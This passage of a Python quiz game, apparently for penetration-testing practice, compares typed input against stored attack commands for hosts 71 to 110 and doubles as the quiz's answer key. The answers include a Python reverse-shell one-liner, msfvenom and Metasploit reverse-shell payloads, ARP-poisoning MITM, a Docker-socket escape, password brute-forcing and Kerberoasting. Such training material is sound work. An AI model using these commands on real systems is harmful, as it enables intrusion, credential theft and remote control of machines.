            print(Fore.GREEN + "Output: Traffic intercepted and analyzed. Credentials found." + Style.RESET_ALL)
            points += 1
            break
        else:
            print(Fore.RED + "Try Harder" + Style.RESET_ALL)

# Host 71: Insecure Direct Object Reference (IDOR)
def host_seventy_one():
    global points
    print(Fore.CYAN + "Points: " + str(points) + Fore.RESET)
    while True:
        print(Fore.GREEN + "Host 71: Insecure Direct Object Reference (IDOR)" + Style.RESET_ALL)
        print("Your task is to exploit an IDOR vulnerability to access unauthorized data.")
        print(Fore.YELLOW + "Hint: Manipulate object references in the URL." + Style.RESET_ALL)
        cmd1 = "curl 'http://192.168.1.71/data.php?id=500'"
        user_input = ask("kali@try-harder:~$ ")
        if check(user_input, cmd1):
            print(Fore.GREEN + "Output: Unauthorized data accessed." + Style.RESET_ALL)
            points += 1
            break
        else:
            print(Fore.RED + "Try Harder" + Style.RESET_ALL)

# Host 72: S3 Bucket Enumeration
def host_seventy_two():
    global points
    print(Fore.CYAN + "Points: " + str(points) + Fore.RESET)
    while True:
        print(Fore.GREEN + "Host 72: S3 Bucket Enumeration" + Style.RESET_ALL)
        print("Your task is to enumerate S3 buckets.")
        print(Fore.YELLOW + "Hint: Use a tool like 'aws s3 ls'." + Style.RESET_ALL)
        cmd1 = "aws s3 ls s3://target-bucket"
        user_input = ask("kali@try-harder:~$ ")
        if check(user_input, cmd1):
            print(Fore.GREEN + "Output: S3 bucket enumerated. Sensitive files found." + Style.RESET_ALL)
            points += 1
            break
        else:
            print(Fore.RED + "Try Harder" + Style.RESET_ALL)

# Host 73: Man-in-the-Middle (MITM) Attacks
def host_seventy_three():
    global points
    print(Fore.CYAN + "Points: " + str(points) + Fore.RESET)
    while True:
        print(Fore.GREEN + "Host 73: Man-in-the-Middle (MITM) Attacks" + Style.RESET_ALL)
        print("Your task is to perform a MITM attack.")
        print(Fore.YELLOW + "Hint: Use a tool like Ettercap or ARP poisoning." + Style.RESET_ALL)
        cmd1 = "ettercap -T -i eth0 -M arp:remote /192.168.1.73//"
        user_input = ask("kali@try-harder:~$ ")
        if check(user_input, cmd1):
            print(Fore.GREEN + "Output: MITM attack successful. Data captured." + Style.RESET_ALL)
            points += 1
            break
        else:
            print(Fore.RED + "Try Harder" + Style.RESET_ALL)

# Host 74: Clickjacking
def host_seventy_four():
    global points
    print(Fore.CYAN + "Points: " + str(points) + Fore.RESET)
    while True:
        print(Fore.GREEN + "Host 74: Clickjacking" + Style.RESET_ALL)
        print("Your task is to exploit a Clickjacking vulnerability.")
        print(Fore.YELLOW + "Hint: Craft an HTML page to embed the target site." + Style.RESET_ALL)
        cmd1 = "nano clickjacking.html"
        user_input = ask("kali@try-harder:~$ ")
        if check(user_input, cmd1):
            print(Fore.GREEN + "Output: Clickjacking attack successful. User action hijacked." + Style.RESET_ALL)
            points += 1
            break
        else:
            print(Fore.RED + "Try Harder" + Style.RESET_ALL)

# Host 75: Reverse Engineering
def host_seventy_five():
    global points
    print(Fore.CYAN + "Points: " + str(points) + Fore.RESET)
    while True:
        print(Fore.GREEN + "Host 75: Reverse Engineering" + Style.RESET_ALL)
        print("Your task is to reverse engineer a binary to find a hidden flag.")
        print(Fore.YELLOW + "Hint: Use a tool like Ghidra or IDA Pro." + Style.RESET_ALL)
        cmd1 = "ghidra"
        user_input = ask("kali@try-harder:~$ ")
        if check(user_input, cmd1):
            print(Fore.GREEN + "Output: Flag found in binary. Reverse engineering successful." + Style.RESET_ALL)
            points += 1
            break
        else:
            print(Fore.RED + "Try Harder" + Style.RESET_ALL)

# Host 76: Exploiting Weak Cryptography
def host_seventy_six():
    global points
    print(Fore.CYAN + "Points: " + str(points) + Fore.RESET)
    while True:
        print(Fore.GREEN + "Host 76: Exploiting Weak Cryptography" + Style.RESET_ALL)
        print("Your task is to crack weak encryption.")
        print(Fore.YELLOW + "Hint: Use a tool like John the Ripper or hashcat." + Style.RESET_ALL)
        cmd1 = "john --wordlist=rockyou.txt hash.txt"
        user_input = ask("kali@try-harder:~$ ")
        if check(user_input, cmd1):
            print(Fore.GREEN + "Output: Hash cracked! Password is 'password123'." + Style.RESET_ALL)
            points += 1
            break
        else:
            print(Fore.RED + "Try Harder" + Style.RESET_ALL)

# Host 77: API Abuse
def host_seventy_seven():
    global points
    print(Fore.CYAN + "Points: " + str(points) + Fore.RESET)
    while True:
        print(Fore.GREEN + "Host 77: API Abuse" + Style.RESET_ALL)
        print("Your task is to abuse insecure API endpoints.")
        print(Fore.YELLOW + "Hint: Use Postman or curl to manipulate API requests." + Style.RESET_ALL)
        cmd1 = "curl -X POST 'http://192.168.1.77/api/users' -d 'admin=true'"
        user_input = ask("kali@try-harder:~$ ")
        if check(user_input, cmd1):
            print(Fore.GREEN + "Output: API abused successfully. Admin access gained." + Style.RESET_ALL)
            points += 1
            break
        else:
            print(Fore.RED + "Try Harder" + Style.RESET_ALL)

# Host 78: Privilege Escalation via Sudo
def host_seventy_eight():
    global points
    print(Fore.CYAN + "Points: " + str(points) + Fore.RESET)
    while True:
        print(Fore.GREEN + "Host 78: Privilege Escalation via Sudo" + Style.RESET_ALL)
        print("Your task is to exploit a misconfigured sudo permission.")
        print(Fore.YELLOW + "Hint: Use 'sudo -l' to list allowed commands." + Style.RESET_ALL)
        cmd1 = "sudo -u root /bin/sh"
        user_input = ask("kali@try-harder:~$ ")
        if check(user_input, cmd1):
            print(Fore.GREEN + "Output: Privilege escalated to root." + Style.RESET_ALL)
            points += 1
            break
        else:
            print(Fore.RED + "Try Harder" + Style.RESET_ALL)

# Host 79: Docker Container Escapes
def host_seventy_nine():
    global points
    print(Fore.CYAN + "Points: " + str(points) + Fore.RESET)
    while True:
        print(Fore.GREEN + "Host 79: Docker Container Escapes" + Style.RESET_ALL)
        print("Your task is to escape from a Docker container.")
        print(Fore.YELLOW + "Hint: Exploit the Docker socket or misconfigured permissions." + Style.RESET_ALL)
        cmd1 = "docker -H unix:///var/run/docker.sock run -v /:/mnt --rm -it alpine chroot /mnt"
        user_input = ask("kali@try-harder:~$ ")
        if check(user_input, cmd1):
            print(Fore.GREEN + "Output: Escaped from Docker container. Host system accessed." + Style.RESET_ALL)
            points += 1
            break
        else:
            print(Fore.RED + "Try Harder" + Style.RESET_ALL)

# Host 80: Server Misconfigurations
def host_eighty():
    global points
    print(Fore.CYAN + "Points: " + str(points) + Fore.RESET)
    while True:
        print(Fore.GREEN + "Host 80: Server Misconfigurations" + Style.RESET_ALL)
        print("Your task is to exploit a server misconfiguration.")
        print(Fore.YELLOW + "Hint: Check for exposed config files or directories." + Style.RESET_ALL)
        cmd1 = "curl 'http://192.168.1.80/.env'"
        user_input = ask("kali@try-harder:~$ ")
        if check(user_input, cmd1):
            print(Fore.GREEN + "Output: Server misconfiguration exploited. Sensitive data accessed." + Style.RESET_ALL)
            points += 1
            break
        else:
            print(Fore.RED + "Try Harder" + Style.RESET_ALL)

# Host 81: Side-Channel Attacks
def host_eighty_one():
    global points
    print(Fore.CYAN + "Points: " + str(points) + Fore.RESET)
    while True:
        print(Fore.GREEN + "Host 81: Side-Channel Attacks" + Style.RESET_ALL)
        print("Your task is to perform a timing attack to leak data.")
        print(Fore.YELLOW + "Hint: Observe response times and make educated guesses." + Style.RESET_ALL)
        cmd1 = "python3 timing_attack.py"
        user_input = ask("kali@try-harder:~$ ")
        if check(user_input, cmd1):
            print(Fore.GREEN + "Output: Timing attack successful. Data leaked." + Style.RESET_ALL)
            points += 1
            break
        else:
            print(Fore.RED + "Try Harder" + Style.RESET_ALL)

# Host 82: Jailbreaking/Rooting Devices
def host_eighty_two():
    global points
    print(Fore.CYAN + "Points: " + str(points) + Fore.RESET)
    while True:
        print(Fore.GREEN + "Host 82: Jailbreaking/Rooting Devices" + Style.RESET_ALL)
        print("Your task is to jailbreak a test iOS device.")
        print(Fore.YELLOW + "Hint: Use a tool like unc0ver or checkra1n." + Style.RESET_ALL)
        cmd1 = "checkra1n -c"
        user_input = ask("kali@try-harder:~$ ")
        if check(user_input, cmd1):
            print(Fore.GREEN + "Output: iOS device jailbroken successfully." + Style.RESET_ALL)
            points += 1
            break
        else:
            print(Fore.RED + "Try Harder" + Style.RESET_ALL)

# Host 83: Packet Crafting
def host_eighty_three():
    global points
    print(Fore.CYAN + "Points: " + str(points) + Fore.RESET)
    while True:
        print(Fore.GREEN + "Host 83: Packet Crafting" + Style.RESET_ALL)
        print("Your task is to craft packets to exploit a vulnerability.")
        print(Fore.YELLOW + "Hint: Use a tool like Scapy." + Style.RESET_ALL)
        cmd1 = "scapy"
        cmd2 = "send(IP(dst='192.168.1.83')/ICMP())"
        user_input1 = ask("kali@try-harder:~$ ")
        user_input2 = ask(">>> ")
        if check(user_input1, cmd1) and check(user_input2, cmd2):
            print(Fore.GREEN + "Output: Packets crafted and sent. Vulnerability exploited." + Style.RESET_ALL)
            points += 1
            break
        else:
            print(Fore.RED + "Try Harder" + Style.RESET_ALL)

# Host 84: Web Cache Poisoning
def host_eighty_four():
    global points
    print(Fore.CYAN + "Points: " + str(points) + Fore.RESET)
    while True:
        print(Fore.GREEN + "Host 84: Web Cache Poisoning" + Style.RESET_ALL)
        print("Your task is to poison the web cache to serve malicious content.")
        print(Fore.YELLOW + "Hint: Manipulate HTTP headers." + Style.RESET_ALL)
        cmd1 = "curl -H 'X-Forwarded-Host: evil.com' http://192.168.1.84"
        user_input = ask("kali@try-harder:~$ ")
        if check(user_input, cmd1):
            print(Fore.GREEN + "Output: Web cache poisoned. Malicious content served." + Style.RESET_ALL)
            points += 1
            break
        else:
            print(Fore.RED + "Try Harder" + Style.RESET_ALL)

# Host 85: DLL Hijacking
def host_eighty_five():
    global points
    print(Fore.CYAN + "Points: " + str(points) + Fore.RESET)
    while True:
        print(Fore.GREEN + "Host 85: DLL Hijacking" + Style.RESET_ALL)
        print("Your task is to exploit a DLL hijacking vulnerability.")
        print(Fore.YELLOW + "Hint: Place a malicious DLL in the application directory." + Style.RESET_ALL)
        cmd1 = "cp evil.dll /path/to/app/"
        user_input = ask("kali@try-harder:~$ ")
        if check(user_input, cmd1):
            print(Fore.GREEN + "Output: DLL hijacking successful. Code executed." + Style.RESET_ALL)
            points += 1
            break
        else:
            print(Fore.RED + "Try Harder" + Style.RESET_ALL)

# Host 86: Web Shell Upload
def host_eighty_six():
    global points
    print(Fore.CYAN + "Points: " + str(points) + Fore.RESET)
    while True:
        print(Fore.GREEN + "Host 86: Web Shell Upload" + Style.RESET_ALL)
        print("Your task is to upload a web shell.")
        print(Fore.YELLOW + "Hint: Use Burp Suite to intercept the request and modify it." + Style.RESET_ALL)
        cmd1 = "nc 192.168.1.86 4444"
        user_input = ask("kali@try-harder:~$ ")
        if check(user_input, cmd1):
            print(Fore.GREEN + "Output: Web shell uploaded and connected." + Style.RESET_ALL)
            points += 1
            break
        else:
            print(Fore.RED + "Try Harder" + Style.RESET_ALL)

# Host 87: DNS Rebinding Attack
def host_eighty_seven():
    global points
    print(Fore.CYAN + "Points: " + str(points) + Fore.RESET)
    while True:
        print(Fore.GREEN + "Host 87: DNS Rebinding Attack" + Style.RESET_ALL)
        print("Your task is to perform a DNS rebinding attack.")
        print(Fore.YELLOW + "Hint: Use dnsmasq to manipulate DNS responses." + Style.RESET_ALL)
        cmd1 = "dnsmasq --address=/target/192.168.1.87"
        user_input = ask("kali@try-harder:~$ ")
        if check(user_input, cmd1):
            print(Fore.GREEN + "Output: DNS rebinding successful. Target compromised." + Style.RESET_ALL)
            points += 1
            break
        else:
            print(Fore.RED + "Try Harder" + Style.RESET_ALL)

# Host 88: Insecure Deserialization
def host_eighty_eight():
    global points
    print(Fore.CYAN + "Points: " + str(points) + Fore.RESET)
    while True:
        print(Fore.GREEN + "Host 88: Insecure Deserialization" + Style.RESET_ALL)
        print("Your task is to exploit insecure deserialization.")
        print(Fore.YELLOW + "Hint: Generate a serialized payload using ysoserial." + Style.RESET_ALL)
        cmd1 = "ysoserial -g CommonsCollections5 -o raw 'nc 192.168.1.88 4444'"
        user_input = ask("kali@try-harder:~$ ")
        if check(user_input, cmd1):
            print(Fore.GREEN + "Output: Deserialization successful. Reverse shell obtained." + Style.RESET_ALL)
            points += 1
            break
        else:
            print(Fore.RED + "Try Harder" + Style.RESET_ALL)

# Host 89: Subdomain Takeover
def host_eighty_nine():
    global points
    print(Fore.CYAN + "Points: " + str(points) + Fore.RESET)
    while True:
        print(Fore.GREEN + "Host 89: Subdomain Takeover" + Style.RESET_ALL)
        print("Your task is to perform a subdomain takeover.")
        print(Fore.YELLOW + "Hint: Use a tool like subjack to check for vulnerable subdomains." + Style.RESET_ALL)
        cmd1 = "subjack -w subdomains.txt -t 100 -o results.txt -ssl"
        user_input = ask("kali@try-harder:~$ ")
        if check(user_input, cmd1):
            print(Fore.GREEN + "Output: Subdomain takeover successful. Pointed to your server." + Style.RESET_ALL)
            points += 1
            break
        else:
            print(Fore.RED + "Try Harder" + Style.RESET_ALL)

# Host 90: Kerberoasting
def host_ninety():
    global points
    print(Fore.CYAN + "Points: " + str(points) + Fore.RESET)
    while True:
        print(Fore.GREEN + "Host 90: Kerberoasting" + Style.RESET_ALL)
        print("Your task is to perform a Kerberoasting attack.")
        print(Fore.YELLOW + "Hint: Request a service ticket and crack it offline." + Style.RESET_ALL)
        cmd1 = "GetUserSPNs.py DOMAIN/username -request"
        cmd2 = "john --wordlist=rockyou.txt hash.txt"
        user_input1 = ask("kali@try-harder:~$ ")
        user_input2 = ask("kali@try-harder:~$ ")
        if check(user_input1, cmd1) and check(user_input2, cmd2):
            print(Fore.GREEN + "Output: Kerberoasting successful. Credentials obtained." + Style.RESET_ALL)
            points += 1
            break
        else:
            print(Fore.RED + "Try Harder" + Style.RESET_ALL)

# Host 91: Bypassing Network Segmentation
def host_ninety_one():
    global points
    print(Fore.CYAN + "Points: " + str(points) + Fore.RESET)
    while True:
        print(Fore.GREEN + "Host 91: Bypassing Network Segmentation" + Style.RESET_ALL)
        print("Your task is to bypass network segmentation to reach a target.")
        print(Fore.YELLOW + "Hint: You'll need to pivot through multiple hosts." + Style.RESET_ALL)
        cmd1 = "ssh user@192.168.1.91 -L 8080:192.168.1.100:80"
        cmd2 = "curl http://localhost:8080"
        user_input1 = ask("kali@try-harder:~$ ")
        user_input2 = ask("kali@try-harder:~$ ")
        if check(user_input1, cmd1) and check(user_input2, cmd2):
            print(Fore.GREEN + "Output: Network segmentation bypassed. Target reached." + Style.RESET_ALL)
            points += 1
            break
        else:
            print(Fore.RED + "Try Harder" + Style.RESET_ALL)

# Host 92: Advanced SQL Injection (Time-Based Blind)
def host_ninety_two():
    global points
    print(Fore.CYAN + "Points: " + str(points) + Fore.RESET)
    while True:
        print(Fore.GREEN + "Host 92: Advanced SQL Injection (Time-Based Blind)" + Style.RESET_ALL)
        print("Your task is to perform a Time-Based Blind SQL Injection.")
        print(Fore.YELLOW + "Hint: Use a tool like sqlmap with custom tampering scripts." + Style.RESET_ALL)
        cmd1 = "sqlmap -u http://192.168.1.92/login.php --data='user=*&pass=*' --level=5 --risk=3 --tamper=space2comment"
        cmd2 = "--dbs"
        user_input1 = ask("kali@try-harder:~$ ")
        user_input2 = ask("sqlmap> ")
        if check(user_input1, cmd1) and check(user_input2, cmd2):
            print(Fore.GREEN + "Output: Time-Based Blind SQL Injection successful. Databases enumerated." + Style.RESET_ALL)
            points += 1
            break
        else:
            print(Fore.RED + "Try Harder" + Style.RESET_ALL)

# Host 93: Cracking Password Hashes (Advanced)
def host_ninety_three():
    global points
    print(Fore.CYAN + "Points: " + str(points) + Fore.RESET)
    while True:
        print(Fore.GREEN + "Host 93: Cracking Password Hashes (Advanced)" + Style.RESET_ALL)
        print("Your task is to crack an Argon2 hash.")
        print(Fore.YELLOW + "Hint: Use John the Ripper with a powerful wordlist and rules." + Style.RESET_ALL)
        cmd1 = "john --wordlist=rockyou.txt --rules=Jumbo hash.txt"
        cmd2 = "--show"
        user_input1 = ask("kali@try-harder:~$ ")
        user_input2 = ask("kali@try-harder:~$ ")
        if check(user_input1, cmd1) and check(user_input2, cmd2):
            print(Fore.GREEN + "Output: Argon2 hash cracked. Password obtained." + Style.RESET_ALL)
            points += 1
            break
        else:
            print(Fore.RED + "Try Harder" + Style.RESET_ALL)

# Host 94: Social Engineering Toolkit (SET) Advanced
def host_ninety_four():
    global points
    print(Fore.CYAN + "Points: " + str(points) + Fore.RESET)
    while True:
        print(Fore.GREEN + "Host 94: Social Engineering Toolkit (SET) Advanced" + Style.RESET_ALL)
        print("Your task is to clone a website and harvest credentials.")
        print(Fore.YELLOW + "Hint: Use the Social Engineering Toolkit (SET)." + Style.RESET_ALL)
        cmd1 = "setoolkit"
        cmd2 = "1"
        cmd3 = "2"
        cmd4 = "3"
        user_input1 = ask("kali@try-harder:~$ ")
        user_input2 = ask("set> ")
        user_input3 = ask("set> ")
        user_input4 = ask("set> ")
        if check(user_input1, cmd1) and check(user_input2, cmd2) and check(user_input3, cmd3) and check(user_input4, cmd4):
            print(Fore.GREEN + "Output: Website cloned. Credentials harvested." + Style.RESET_ALL)
            points += 1
            break
        else:
            print(Fore.RED + "Try Harder" + Style.RESET_ALL)

# Host 95: Advanced Malware Analysis
def host_ninety_five():
    global points
    print(Fore.CYAN + "Points: " + str(points) + Fore.RESET)
    while True:
        print(Fore.GREEN + "Host 95: Advanced Malware Analysis" + Style.RESET_ALL)
        print("Your task is to perform a dynamic analysis of a malware sample.")
        print(Fore.YELLOW + "Hint: Use tools like Wireshark and Process Monitor in a sandboxed environment." + Style.RESET_ALL)
        cmd1 = "wireshark -i eth0"
        cmd2 = "procmon"
        user_input1 = ask("kali@try-harder:~$ ")
        user_input2 = ask("kali@try-harder:~$ ")
        if check(user_input1, cmd1) and check(user_input2, cmd2):
            print(Fore.GREEN + "Output: Dynamic analysis complete. Malware behavior documented." + Style.RESET_ALL)
            points += 1
            break
        else:
            print(Fore.RED + "Try Harder" + Style.RESET_ALL)
# Host 96: Capture the Flag (CTF) 1
def host_ninety_six():
    global points
    print(Fore.CYAN + "Points: " + str(points) + Fore.RESET)
    while True:
        print(Fore.GREEN + "Host 96: Capture the Flag (CTF) 1" + Style.RESET_ALL)
        print("Your task is to capture the flag on this box through a multi-stage attack.")
        print(Fore.YELLOW + "Hint: Enumeration is key. Start with a full port scan." + Style.RESET_ALL)
        cmd1 = "nmap -p- 192.168.1.96"
        cmd2 = "gobuster dir -u http://192.168.1.96 -w /usr/share/wordlists/dirbuster/directory-list-2.3-small.txt"
        cmd3 = "nc 192.168.1.96 4444"
        user_input1 = ask("kali@try-harder:~$ ")
        user_input2 = ask("kali@try-harder:~$ ")
        user_input3 = ask("kali@try-harder:~$ ")
        if check(user_input1, cmd1) and check(user_input2, cmd2) and check(user_input3, cmd3):
            print(Fore.GREEN + "Output: Flag captured! Well done!" + Style.RESET_ALL)
            points += 1
            break
        else:
            print(Fore.RED + "Try Harder" + Style.RESET_ALL)

# Host 97: Capture the Flag (CTF) 2
def host_ninety_seven():
    global points
    print(Fore.CYAN + "Points: " + str(points) + Fore.RESET)
    while True:
        print(Fore.GREEN + "Host 97: Capture the Flag (CTF) 2" + Style.RESET_ALL)
        print("Your task is to capture the flag using a variety of advanced techniques.")
        print(Fore.YELLOW + "Hint: Start with exploiting an SQL injection to gain initial access." + Style.RESET_ALL)
        cmd1 = "sqlmap -u http://192.168.1.97/login.php --data='user=*&pass=*' --dbs"
        cmd2 = "searchsploit linux kernel 4.4"
        cmd3 = "msfvenom -p linux/x64/shell_reverse_tcp LHOST=192.168.1.98 LPORT=4444 -f elf > shell.elf"
        user_input1 = ask("kali@try-harder:~$ ")
        user_input2 = ask("kali@try-harder:~$ ")
        user_input3 = ask("kali@try-harder:~$ ")
        if check(user_input1, cmd1) and check(user_input2, cmd2) and check(user_input3, cmd3):
            print(Fore.GREEN + "Output: Flag captured! Excellent job!" + Style.RESET_ALL)
            points += 1
            break
        else:
            print(Fore.RED + "Try Harder" + Style.RESET_ALL)

# Host 98: Capture the Flag (CTF) 3
def host_ninety_eight():
    global points
    print(Fore.CYAN + "Points: " + str(points) + Fore.RESET)
    while True:
        print(Fore.GREEN + "Host 98: Capture the Flag (CTF) 3" + Style.RESET_ALL)
        print("Your task is to capture the flag using an advanced chained exploit.")
        print(Fore.YELLOW + "Hint: Enumerate the web application for vulnerabilities." + Style.RESET_ALL)
        cmd1 = "nikto -host 192.168.1.98"
        cmd2 = "hydra -l admin -P /usr/share/wordlists/rockyou.txt 192.168.1.98 http-post-form '/login.php:username=^USER^&password=^PASS^:Login Failed'"
        cmd3 = "msfconsole -x 'use exploit/multi/handler; set payload linux/x64/meterpreter/reverse_tcp; set LHOST 192.168.1.98; set LPORT 4444; run'"
        user_input1 = ask("kali@try-harder:~$ ")
        user_input2 = ask("kali@try-harder:~$ ")
        user_input3 = ask("msf5 > ")
        if check(user_input1, cmd1) and check(user_input2, cmd2) and check(user_input3, cmd3):
            print(Fore.GREEN + "Output: Flag captured! You're a pro!" + Style.RESET_ALL)
            points += 1
            break
        else:
            print(Fore.RED + "Try Harder" + Style.RESET_ALL)

# Host 99: Capture the Flag (CTF) 4
def host_ninety_nine():
    global points
    print(Fore.CYAN + "Points: " + str(points) + Fore.RESET)
    while True:
        print(Fore.GREEN + "Host 99: Capture the Flag (CTF) 4" + Style.RESET_ALL)
        print("Your task is to capture the flag using a combination of client-side and server-side exploits.")
        print(Fore.YELLOW + "Hint: Be wary of client-side security controls." + Style.RESET_ALL)
        cmd1 = "beef-xss"
        cmd2 = "nc -lvnp 4444"
        cmd3 = "python3 -c 'import socket,subprocess,os; s=socket.socket(socket.AF_INET,socket.SOCK_STREAM); s.connect((\"192.168.1.99\",4444)); os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2); p=subprocess.call([\"/bin/sh\",\"-i\"]);'"
        user_input1 = ask("kali@try-harder:~$ ")
        user_input2 = ask("kali@try-harder:~$ ")
        user_input3 = ask("kali@try-harder:~$ ")
        if check(user_input1, cmd1) and check(user_input2, cmd2) and check(user_input3, cmd3):
            print(Fore.GREEN + "Output: Flag captured! You're unstoppable!" + Style.RESET_ALL)
            points += 1
            break
        else:
            print(Fore.RED + "Try Harder" + Style.RESET_ALL)

# Host 100: Capture the Flag (CTF) Grand Finale (Enhanced)
def host_one_hundred():
    global points
    print(Fore.CYAN + "Points: " + str(points) + Fore.RESET)
    while True:
        print(Fore.GREEN + "\n--- Welcome to the Grand Finale CTF! ---" + Style.RESET_ALL)
        print(Fore.YELLOW + "You've received a contract to perform a red team engagement against the target organization.\nThis is the final test of your skills. Let's do this!\n" + Style.RESET_ALL)
        
        # Step 1: Initial Enumeration
        print(Fore.CYAN + "\nPhase 1: Initial Enumeration" + Style.RESET_ALL)
        print("Start by performing a basic scan to identify open ports on the target host.")
        cmd1 = "nmap -sS 192.168.1.100"
        user_input1 = ask("kali@try-harder:~$ ")
        if check(user_input1, cmd1):
            print(Fore.GREEN + "Output: Port 22 and 80 are open.\n" + Style.RESET_ALL)
        else:
            print(Fore.RED + "Try Harder\n" + Style.RESET_ALL)
            continue
        
        # Step 2: Web Enumeration
        print(Fore.CYAN + "\nPhase 2: Web Enumeration" + Style.RESET_ALL)
        print("The target has a web server running. Let's enumerate directories to find potential vulnerabilities.")
        cmd2 = "gobuster dir -u http://192.168.1.100 -w /usr/share/wordlists/dirbuster/directory-list-2.3-small.txt"
        user_input2 = ask("kali@try-harder:~$ ")
        if check(user_input2, cmd2):
            print(Fore.GREEN + "Output: /admin and /login found.\n" + Style.RESET_ALL)
        else:
            print(Fore.RED + "Try Harder\n" + Style.RESET_ALL)
            continue
        
        # Step 3: SSH Tunneling (Pivoting)
        print(Fore.CYAN + "\nPhase 3: SSH Tunneling (Pivoting)" + Style.RESET_ALL)
        print("The organization has a firewall that blocks direct access to internal hosts. Create an SSH tunnel to pivot.")
        cmd3 = "ssh -L 8080:192.168.1.101:80 user@192.168.1.100"
        user_input3 = ask("kali@try-harder:~$ ")
        if check(user_input3, cmd3):
            print(Fore.GREEN + "Output: SSH tunnel established. You can now access 192.168.1.101 through localhost:8080.\n" + Style.RESET_ALL)
        else:
            print(Fore.RED + "Try Harder\n" + Style.RESET_ALL)
            continue

        # ... (Additional steps can be added here for further immersion)
        
        # Final Step: Capture The Flag
        print(Fore.CYAN + "\nFinal Phase: Capture The Flag" + Style.RESET_ALL)
        print("You've reached the final challenge. Capture the flag to complete your mission!")
        cmd_final = "cat /root/flag.txt"
        user_input_final = ask("kali@try-harder:~$ ")
        if check(user_input_final, cmd_final):
            print(Fore.GREEN + "Output: Congratulations! You've captured the flag and successfully completed the Grand Finale CTF!\n" + Style.RESET_ALL)
            points += 1
            break
        else:
            print(Fore.RED + "Try Harder\n" + Style.RESET_ALL)
            continue
# Host 104: Fast Port Sweep with Masscan
def host_104():
    global points
    print(Fore.CYAN + "Points: " + str(points) + Fore.RESET)
    while True:
        print(Fore.GREEN + "Host 104: Fast Port Sweep with Masscan" + Style.RESET_ALL)
        print("Your task is to run a fast full-range port sweep against the subnet.")
        print(Fore.YELLOW + "Hint: Use masscan at rate 1000 against 192.168.1.0/24 for all ports." + Style.RESET_ALL)
        cmd1 = "masscan 192.168.1.0/24 -p1-65535 --rate 1000"
        user_input = ask("kali@try-harder:~$ ")
        if check(user_input, cmd1):
            print(Fore.GREEN + "Output: Discovered open port 445/tcp on 192.168.1.104" + Style.RESET_ALL)
            points += 1
            break
        else:
            print(Fore.RED + "Try Harder" + Style.RESET_ALL)

# Host 105: Nmap Vulnerability Scripts
def host_105():
    global points
    print(Fore.CYAN + "Points: " + str(points) + Fore.RESET)
    while True:
        print(Fore.GREEN + "Host 105: Nmap Vulnerability Scripts" + Style.RESET_ALL)
        print("Your task is to run nmap's vulnerability NSE scripts against the host.")
        print(Fore.YELLOW + "Hint: Use the nmap vuln script category against 192.168.1.105." + Style.RESET_ALL)
        cmd1 = "nmap --script vuln 192.168.1.105"
        user_input = ask("kali@try-harder:~$ ")
        if check(user_input, cmd1):
            print(Fore.GREEN + "Output: ms17-010 SMB RCE vulnerability detected." + Style.RESET_ALL)
            points += 1
            break
        else:
            print(Fore.RED + "Try Harder" + Style.RESET_ALL)

# Host 106: DNS Zone Transfer
def host_106():
    global points
    print(Fore.CYAN + "Points: " + str(points) + Fore.RESET)
    while True:
        print(Fore.GREEN + "Host 106: DNS Zone Transfer" + Style.RESET_ALL)
        print("Your task is to attempt a DNS zone transfer to list all records.")
        print(Fore.YELLOW + "Hint: Use dig with axfr against ns1.example.com for the domain example.com." + Style.RESET_ALL)
        cmd1 = "dig axfr example.com @ns1.example.com"
        user_input = ask("kali@try-harder:~$ ")
        if check(user_input, cmd1):
            print(Fore.GREEN + "Output: Zone transfer succeeded. 14 records dumped." + Style.RESET_ALL)
            points += 1
            break
        else:
            print(Fore.RED + "Try Harder" + Style.RESET_ALL)

# Host 107: SMB Enumeration with enum4linux-ng
def host_107():
    global points
    print(Fore.CYAN + "Points: " + str(points) + Fore.RESET)
    while True:
        print(Fore.GREEN + "Host 107: SMB Enumeration with enum4linux-ng" + Style.RESET_ALL)
        print("Your task is to enumerate users and shares over SMB.")
        print(Fore.YELLOW + "Hint: Run enum4linux-ng with all options against 192.168.1.107." + Style.RESET_ALL)
        cmd1 = "enum4linux-ng -A 192.168.1.107"
        user_input = ask("kali@try-harder:~$ ")
        if check(user_input, cmd1):
            print(Fore.GREEN + "Output: Domain users and shares enumerated." + Style.RESET_ALL)
            points += 1
            break
        else:
            print(Fore.RED + "Try Harder" + Style.RESET_ALL)

# Host 108: Listing SMB Shares with smbclient
def host_108():
    global points
    print(Fore.CYAN + "Points: " + str(points) + Fore.RESET)
    while True:
        print(Fore.GREEN + "Host 108: Listing SMB Shares with smbclient" + Style.RESET_ALL)
        print("Your task is to list the SMB shares available as a null session.")
        print(Fore.YELLOW + "Hint: Use smbclient to list shares on 192.168.1.108 with no password." + Style.RESET_ALL)
        cmd1 = "smbclient -L //192.168.1.108 -N"
        user_input = ask("kali@try-harder:~$ ")
        if check(user_input, cmd1):
            print(Fore.GREEN + "Output: Sharename  Type  Comment  ---  ADMIN$  IPC$  backups" + Style.RESET_ALL)
            points += 1
            break
        else:
            print(Fore.RED + "Try Harder" + Style.RESET_ALL)

# Host 109: SMB Share Permissions with smbmap
def host_109():
    global points
    print(Fore.CYAN + "Points: " + str(points) + Fore.RESET)
    while True:
        print(Fore.GREEN + "Host 109: SMB Share Permissions with smbmap" + Style.RESET_ALL)
        print("Your task is to map share read/write permissions.")
        print(Fore.YELLOW + "Hint: Run smbmap against 192.168.1.109 as guest." + Style.RESET_ALL)
        cmd1 = "smbmap -H 192.168.1.109 -u guest -p ''"
        user_input = ask("kali@try-harder:~$ ")
        if check(user_input, cmd1):
            print(Fore.GREEN + "Output: backups  READ ONLY  share  READ, WRITE" + Style.RESET_ALL)
            points += 1
            break
        else:
            print(Fore.RED + "Try Harder" + Style.RESET_ALL)

# Host 110: RPC User Enumeration
def host_110():
    global points
    print(Fore.CYAN + "Points: " + str(points) + Fore.RESET)
    while True:
        print(Fore.GREEN + "Host 110: RPC User Enumeration" + Style.RESET_ALL)
        print("Your task is to enumerate domain users over RPC.")
        print(Fore.YELLOW + "Hint: Connect with rpcclient as a null user to 192.168.1.110 and query enumdomusers." + Style.RESET_ALL)
        cmd1 = "rpcclient -U '' -N 192.168.1.110 -c enumdomusers"
        user_input = ask("kali@try-harder:~$ ")
        if check(user_input, cmd1):
            print(Fore.GREEN + "Output: user:[administrator] user:[jsmith] user:[svc_sql]" + Style.RESET_ALL)
            points += 1
            break
        else:
            print(Fore.RED + "Try Harder" + Style.RESET_ALL)

# Host 111: NFS Export Enumeration
def host_111():
    global points
